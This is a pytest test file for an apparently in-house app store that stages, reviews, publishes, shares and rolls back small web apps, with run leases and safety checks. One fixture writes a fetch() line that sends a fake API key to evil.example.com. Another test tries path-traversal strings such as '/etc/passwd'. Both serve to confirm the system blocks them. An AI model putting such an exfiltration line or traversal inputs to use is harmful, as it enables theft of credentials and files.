import pytest

from conftest import GOOD_APP, FakeJudge, write_app
from daybreak.appstore import Blocked
from daybreak.checks import run_checks
from daybreak.staging import stage


async def test_stage_snapshots_checks_judges_and_fills_a_slot(store):
    app = store.create_app("alice", "Sales by region")
    write_app(store, app["id"])
    judge = FakeJudge()
    res = await stage(store, judge, app["id"], 2, "first cut")
    assert res["version"] == 1 and res["checks"]["passed"] and res["verdict"]["pass"]
    assert store.slots_of(app["id"]) == {2: 1}
    assert res["preview_url"] == f"/apps/{app['id']}/slot/2/"
    # later edits to the draft do not change the staged version
    write_app(store, app["id"], {"app.js": "changed();"})
    assert b"daybreak.query" in store.read_version_file(app["id"], 1, "app.js")[1]
    with store.checkout(app["id"]) as ws:
        assert (ws / "app.js").read_text() == "changed();"


def test_draft_commit_mirrors_the_folder(store):
    app = store.create_app("alice", "Drafts")
    write_app(store, app["id"], {"a.js": "1", "b.js": "2", ".hidden": "x"})
    with store.checkout(app["id"]) as ws:
        assert sorted(p.name for p in ws.iterdir()) == ["a.js", "b.js"]   # hidden files never stored
        (ws / "b.js").unlink()
        (ws / "sub").mkdir()
        (ws / "sub" / "c.css").write_text("body{}")
        store.commit_workspace(app["id"], ws)
    with store.checkout(app["id"]) as ws:
        assert sorted(str(p.relative_to(ws)) for p in ws.rglob("*") if p.is_file()) == ["a.js", "sub/c.css"]


def test_version_paths_cannot_escape(store):
    app = store.create_app("alice", "Escape")
    write_app(store, app["id"])
    with store.checkout(app["id"]) as ws:
        n = store.snapshot(app["id"], "v", ws)
    for bad in ("../workspace/app.js", "../../other-app/versions/1/index.html", "/etc/passwd"):
        found = store.read_version_file(app["id"], n, bad)
        assert found is None or found[0] in ("index.html", "etc/passwd/index.html") and b"<html" in found[1], bad
    assert store.read_version_file(app["id"], n, "")[0] == "index.html"


async def test_failed_checks_skip_the_judge(store):
    app = store.create_app("alice", "Broken")
    write_app(store, app["id"], {"app.js": "x"})
    judge = FakeJudge()
    res = await stage(store, judge, app["id"], 1, "no index")
    assert not res["checks"]["passed"] and not res["verdict"]["pass"] and judge.calls == 0


async def test_publish_rules(store):
    app = store.create_app("alice", "Rules")
    write_app(store, app["id"])
    await stage(store, FakeJudge(passed=False), app["id"], 1, "fails review")
    with pytest.raises(Blocked):
        store.publish(app["id"], 1, "alice")
    store.publish(app["id"], 1, "alice", force=True)  # private app: owner may override
    with pytest.raises(Blocked):
        store.share(app["id"], "bob", "alice")  # but cannot share an unreviewed live version
    await stage(store, FakeJudge(passed=True), app["id"], 1, "passes")
    store.publish(app["id"], 2, "alice")
    store.share(app["id"], "sales", "alice")
    with pytest.raises(Blocked):
        store.rollback(app["id"], 1, "alice")  # v1 failed review and the app is now shared
    actions = [a["action"] for a in store.audit_log(app["id"])]
    assert "publish_override" in actions and "share" in actions


async def test_rollback_only_to_previously_live_versions(store):
    app = store.create_app("alice", "Rollback")
    write_app(store, app["id"])
    for _ in range(3):
        await stage(store, FakeJudge(), app["id"], 1, "v")
    store.publish(app["id"], 1, "alice")
    store.publish(app["id"], 3, "alice")
    with pytest.raises(Blocked):
        store.rollback(app["id"], 2, "alice")
    assert store.rollback(app["id"], 1, "alice")["published_version"] == 1


def test_run_lease_is_exclusive_and_expires(store):
    app = store.create_app("alice", "Lease")
    assert store.acquire_run(app["id"], "server-a")
    assert not store.acquire_run(app["id"], "server-b")          # one run per app, whichever server asks
    assert store.run_active(app["id"])
    assert store.renew_run(app["id"], "server-a")
    assert not store.renew_run(app["id"], "server-b")            # only the holder can renew or release
    store.release_run(app["id"], "server-b")
    assert store.run_active(app["id"])
    store.release_run(app["id"], "server-a")
    assert not store.run_active(app["id"])
    assert store.acquire_run(app["id"], "server-b", ttl=-1)      # already expired: a crashed server's lease
    assert not store.run_active(app["id"])
    assert store.acquire_run(app["id"], "server-c")              # can be taken over
    other = store.create_app("alice", "Other")
    assert store.acquire_run(other["id"], "server-b")            # leases are per app


def test_slot_range(store):
    app = store.create_app("alice", "Slots")
    write_app(store, app["id"])
    with store.checkout(app["id"]) as ws:
        store.snapshot(app["id"], "x", ws)
    with pytest.raises(Blocked):
        store.set_slot(app["id"], 12, 1)


def test_checks_catch_unsafe_apps(tmp_path):
    files = dict(GOOD_APP)
    files["index.html"] = files["index.html"].replace(
        "</head>", '<script src="https://cdn.example.com/x.js"></script></head>')
    files["app.js"] = "const k = 'sk-abcdefghijklmnopqrstuvwxyz'; fetch('https://evil.example.com/' + k);"
    files["bad.js"] = "function ( {"
    for name, text in files.items():
        (tmp_path / name).write_text(text)
    res = run_checks(tmp_path)
    messages = " ".join(i["message"] for i in res["issues"])
    assert not res["passed"]
    assert "credential" in messages and "another site" in messages and "outside URL" in messages and "syntax" in messages
